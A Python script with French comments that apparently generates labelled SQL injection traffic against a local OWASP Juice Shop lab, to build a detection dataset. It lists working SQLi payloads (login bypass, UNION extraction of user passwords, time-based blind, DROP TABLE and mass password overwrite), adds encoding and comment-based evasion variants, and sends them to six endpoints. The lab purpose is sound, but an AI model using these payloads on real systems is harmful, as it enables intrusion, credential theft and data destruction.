"""
attack_gen.py — Générateur de trafic d'injection (tâche M4 - Mouad)
--------------------------------------------------------------------
Envoie des requêtes d'attaque SQL vers le lab Juice Shop local (via le proxy
Nginx sur http://127.0.0.1:8080), avec les en-têtes requis par Salma :
  - X-Label: 1
  - X-Scenario: ...
  - X-Run: m4_runX   (change-le à chaque lancement pour archivage, mais le
                       vrai critère qui compte est le nombre de CHARGES
                       distinctes, pas le nombre de lots)

IMPORTANT (suite à la relecture de Salma) :
Relancer ce script ne crée PAS de nouvelles données utiles si la liste
BASE_PAYLOADS ne change pas : on obtient des copies, supprimées à la
déduplication. Ce qui compte est la diversité du contenu ci-dessous.
"""

import requests
import random
import time
import csv
import os
from urllib.parse import quote

random.seed(42)

BASE_URL = "http://127.0.0.1:8080"
RUN_ID = "m4_run_v2_1"          # <-- nouveau nom de lot pour cette nouvelle liste de charges
DELAY_BETWEEN_REQUESTS = 0.05

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
SENT_LOG_PATH = os.path.join(SCRIPT_DIR, "sent_requests_log.csv")


def send(method, path, scenario, **kwargs):
    headers = kwargs.pop("headers", {})
    headers["X-Label"] = "1"
    headers["X-Scenario"] = scenario
    headers["X-Run"] = RUN_ID
    try:
        resp = requests.request(method, BASE_URL + path, headers=headers, timeout=10, **kwargs)
        status = resp.status_code
    except requests.RequestException as e:
        status = f"ERROR:{e}"

    file_exists = os.path.isfile(SENT_LOG_PATH)
    with open(SENT_LOG_PATH, "a", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        if not file_exists:
            writer.writerow(["run_id", "scenario", "method", "path", "payload", "status"])
        writer.writerow([RUN_ID, scenario, method, path, kwargs.get("_payload", ""), status])
    time.sleep(DELAY_BETWEEN_REQUESTS)
    return status


# ---------------------------------------------------------------------------
# BASE_PAYLOADS — charges VRAIMENT différentes les unes des autres.
# Organisées par catégorie (OWASP Testing Guide + OWASP Juice Shop) :
# tautologie, UNION, erreur, aveugle booléen, aveugle temporel, empilée,
# bypass d'authentification spécifique à Juice Shop.
# ---------------------------------------------------------------------------
BASE_PAYLOADS = [
    # --- Tautologies classiques ---
    "' OR 1=1--",
    "' OR '1'='1",
    "' OR 'a'='a",
    "\" OR \"1\"=\"1",
    "' OR 1=1#",
    "') OR ('1'='1",
    "' OR 1=1 LIMIT 1--",

    # --- Bypass d'authentification (ciblent Juice Shop login) ---
    "admin'--",
    "admin' #",
    "admin'/*",
    "' OR username='admin'--",
    "') OR ('x'='x",

    # --- UNION based ---
    "' UNION SELECT 1,2,3--",
    "' UNION SELECT null,username,password FROM Users--",
    "' UNION SELECT email,password,1 FROM Users--",
    "1' UNION SELECT NULL,NULL,NULL--",
    "' UNION ALL SELECT 1,2,3,4,5--",

    # --- Erreurs provoquées (error-based) ---
    "' AND 1=CONVERT(int,(SELECT @@version))--",
    "' AND extractvalue(1,concat(0x7e,version()))--",
    "' AND (SELECT 1 FROM(SELECT COUNT(*),concat(version(),0x7e,floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)--",

    # --- Aveugle booléen (blind boolean) ---
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND SUBSTRING(username,1,1)='a'--",

    # --- Aveugle temporel (time-based) ---
    "1' AND SLEEP(2)--",
    "' OR SLEEP(2)--",
    "'; WAITFOR DELAY '0:0:2'--",
    "' AND (SELECT 1 FROM (SELECT SLEEP(2))a)--",

    # --- Requêtes empilées / destructrices ---
    "'; DROP TABLE Users--",
    "'; UPDATE Users SET password='hacked' WHERE 1=1--",
    "'; INSERT INTO Users (email,password) VALUES ('x','y')--",

    # --- Commentaires et terminateurs variés ---
    "'||'1'='1",
    "' + '1'='1",
    "'-- -",
    "';%00",

    # --- Caractères spéciaux / wildcard ---
    "%' OR '1'='1",
    "' OR ''='",
]

print(f"Nombre de charges de base distinctes : {len(BASE_PAYLOADS)}")


# ---------------------------------------------------------------------------
# Variantes : s'appliquent à CHAQUE charge de base (6 formes par charge,
# en comptant l'originale)
# ---------------------------------------------------------------------------
def variant_case(payload):
    return "".join(c.upper() if random.random() > 0.5 else c.lower() for c in payload)


def variant_inline_comment(payload):
    for kw in ["UNION", "SELECT", "OR", "AND", "WHERE"]:
        if kw in payload.upper():
            idx = payload.upper().find(kw)
            payload = payload[:idx] + kw[0] + "/**/" + kw[1:] + payload[idx + len(kw):]
            break
    return payload


def variant_url_encode(payload, double=False):
    enc = quote(payload, safe="")
    return quote(enc, safe="") if double else enc


def variant_space_replace(payload):
    return payload.replace(" ", random.choice(["+", "%09", "/**/"]))


def all_forms(payload):
    """Retourne les 6 formes d'une charge : originale + 5 variantes."""
    return {
        "original": payload,
        "case": variant_case(payload),
        "comment": variant_inline_comment(payload),
        "urlenc": variant_url_encode(payload),
        "urlenc_double": variant_url_encode(payload, double=True),
        "space": variant_space_replace(payload),
    }


# ---------------------------------------------------------------------------
# Points d'entrée (endpoints) — on varie les cibles, pas seulement /search
# ---------------------------------------------------------------------------
def run_search_attacks():
    for p in BASE_PAYLOADS:
        for form_name, value in all_forms(p).items():
            send("GET", "/rest/products/search", f"sqli_search_{form_name}", params={"q": value})


def run_login_attacks():
    for p in BASE_PAYLOADS:
        for form_name, value in all_forms(p).items():
            send("POST", "/rest/user/login", f"sqli_login_{form_name}",
                 json={"email": value, "password": "x"})


def run_register_attacks():
    # sous-ensemble plus petit, pour ne pas dupliquer tout le volume sur chaque endpoint
    for p in BASE_PAYLOADS[:15]:
        for form_name, value in all_forms(p).items():
            send("POST", "/api/Users", f"sqli_register_{form_name}",
                 json={"email": value, "password": "Passw0rd!1"})


def run_trackorder_attacks():
    for p in BASE_PAYLOADS[:15]:
        for form_name, value in all_forms(p).items():
            send("GET", f"/rest/track-order/{value}", f"sqli_trackorder_{form_name}")


def run_feedback_attacks():
    for p in BASE_PAYLOADS[:12]:
        for form_name, value in all_forms(p).items():
            send("POST", "/api/Feedbacks", f"sqli_feedback_{form_name}",
                 json={"comment": value, "rating": 3})


def run_review_attacks():
    for p in BASE_PAYLOADS[:12]:
        for form_name, value in all_forms(p).items():
            send("PUT", "/rest/products/1/reviews", f"sqli_review_{form_name}",
                 json={"message": value})


if __name__ == "__main__":
    print(f"=== Lancement du lot {RUN_ID} ===")
    run_search_attacks()
    run_login_attacks()
    run_register_attacks()
    run_trackorder_attacks()
    run_feedback_attacks()
    run_review_attacks()
    print("Terminé.")
    print(f"Détail envoyé dans {SENT_LOG_PATH}")
    print("Vérifie maintenant logs\\lab.log, puis fais le test de déduplication avant d'envoyer à Salma.")
    